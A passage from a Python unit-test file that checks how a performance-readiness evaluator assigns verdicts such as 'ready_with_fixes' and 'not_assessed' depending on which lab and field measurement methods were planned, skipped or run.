                self.assertEqual(VERDICT_GATE.verdict_problems(doc), [])


def gapped(*ids: str) -> list[dict[str, Any]]:
    """Micro comparisons that could not run: the lab tool is missing."""
    return [{"check_id": c, "klass": "micro", "missing": "tool"} for c in ids]


class PlannedMethodsTests(unittest.TestCase):
    """Planned methods are every check that applies; a field row with no field
    data is not applicable; a majority skipped is Not assessed."""

    REGRESSION = comparison({**CLEAN, "candidate": [x + 50 for x in FIVE]})

    def finding(self, severity: str = "med") -> dict[str, Any]:
        return {"id": "perf-1", "check_id": LAB, "severity": severity}

    def area(self, out: dict[str, Any]) -> dict[str, Any]:
        return out["areas"]["performance"]

    def test_a_measured_regression_keeps_its_verdict_without_field_data(self):
        for severity in ("med", "high"):
            with self.subTest(severity):
                out = checks.evaluate(
                    {
                        "comparisons": [self.REGRESSION],
                        "findings": [self.finding(severity)],
                    }
                )
                self.assertEqual(self.area(out)["verdict"], "ready_with_fixes")
                self.assertEqual(out["coverage"]["planned_methods"], [LAB])
                self.assertEqual(out["coverage"]["skipped_methods"], [])
                self.assertEqual(out["run_state"], "complete")

    def test_a_majority_skipped_is_not_assessed_and_a_tie_is_not(self):
        cases = {
            "3 of 4": (gapped("micro-a", "micro-b", "micro-c"), "not_assessed"),
            "2 of 4": (gapped("micro-a", "micro-b"), "ready_with_fixes"),
        }
        for label, (gaps, want) in cases.items():
            with self.subTest(label):
                rows = [self.REGRESSION, *gaps]
                if label == "2 of 4":
                    rows.append(
                        comparison(
                            CLEAN | {"candidate": [x - 100 for x in FIVE]},
                            check_id="lab-two",
                        )
                    )
                out = checks.evaluate(
                    {"comparisons": rows, "findings": [self.finding()]}
                )
                self.assertEqual(self.area(out)["verdict"], want)

    def test_every_planned_lab_and_field_run_is_primary(self):
        out = checks.evaluate(
            {
                "comparisons": [self.REGRESSION, *gapped("micro-a")],
                "field": {"lcp": 1000},
                "findings": [self.finding()],
            }
        )
        self.assertEqual(len(out["coverage"]["planned_methods"]), 3)
        self.assertEqual(
            out["coverage"]["primary_methods"], out["coverage"]["planned_methods"]
        )

    def test_a_pass_whose_primary_methods_were_all_skipped_is_not_assessed(self):
        skipped = [{"method": LAB, "reason": "tool missing"}]
        self.assertEqual(
            checks.area_verdict(
                ["med"], [], 0, [LAB, "field-lcp"], skipped, primary=[LAB]
            ),
            ("not_assessed", "primary method(s) not run: " + LAB + ": tool missing"),
        )
        self.assertEqual(
            checks.area_verdict(
                ["med"], [], 0, [LAB, "field-lcp"], skipped, primary=["field-lcp"]
            ),
            ("ready_with_fixes", None),
        )

    def test_the_reason_counts_the_planned_and_skipped_methods(self):
        out = checks.evaluate(
            {
                "comparisons": [
                    self.REGRESSION,
                    *gapped("micro-a", "micro-b", "micro-c"),
                ],
                "findings": [self.finding()],
            }
        )
        self.assertEqual(
            self.area(out)["not_assessed_reason"],
            f"3 of 4 planned methods not run: {checks.TOOL_MISSING_REASON}",
        )
        self.assertEqual(len(out["coverage"]["planned_methods"]), 4)

    def test_a_blocker_stays_not_ready_with_most_methods_skipped(self):
        out = checks.evaluate(
            {
                "comparisons": [
                    self.REGRESSION,
                    *gapped("micro-a", "micro-b", "micro-c"),
                ],
                "findings": [self.finding("blocker")],
            }
        )
        self.assertEqual(self.area(out)["verdict"], "not_ready")

    def test_a_field_row_with_data_is_planned_and_one_without_is_in_neither_list(self):
        out = checks.evaluate({"field": {"lcp": 1000}})
        self.assertEqual(out["coverage"]["planned_methods"], ["field-lcp"])
        self.assertEqual(out["coverage"]["skipped_methods"], [])
        self.assertEqual(self.area(out)["verdict"], "ready")

    def test_nothing_planned_is_not_assessed_never_ready(self):
        out = checks.evaluate({})
        self.assertEqual(out["coverage"]["planned_methods"], [])
        self.assertEqual(self.area(out)["verdict"], "not_assessed")
        self.assertEqual(
            self.area(out)["not_assessed_reason"], checks.NOTHING_PLANNED_REASON
        )

    def test_the_printed_coverage_passes_the_strict_gate(self):
        cases = {
            "a regression": {
                "comparisons": [self.REGRESSION],
                "findings": [self.finding()],
            },
            "field data only": {"field": {"lcp": 1000}},
            "nothing planned": {},
            "most skipped": {
                "comparisons": [
                    self.REGRESSION,
                    *gapped("micro-a", "micro-b", "micro-c"),
                ],
                "findings": [self.finding()],
            },
        }
        for label, doc in cases.items():
            out = checks.evaluate(doc)
            area, cover = self.area(out), out["coverage"]
            with self.subTest(label):
                full = {
                    "scorecard": {
                        "areas": [
                            {
                                "area": "performance",
                                "applies": True,
                                "verdict": area["verdict"],
                                "not_assessed_reason": area["not_assessed_reason"],
                            }
                        ],
                        "packages": [],
                    },
                    "coverage": [
                        {
                            "area": "performance",
                            "read": True,
                            "ran": True,
                            "measured": True,
                            "browsed": True,
                            "not_assessed_reason": area["not_assessed_reason"],
                            "planned_methods": cover["planned_methods"],
                            "primary_methods": cover["primary_methods"],
                            "skipped_methods": cover["skipped_methods"],
                        }
                    ],
                    "findings": [],
                }
                self.assertEqual(
                    VERDICT_GATE.verdict_problems(full, require_planned=True), []
                )


if __name__ == "__main__":
    unittest.main()
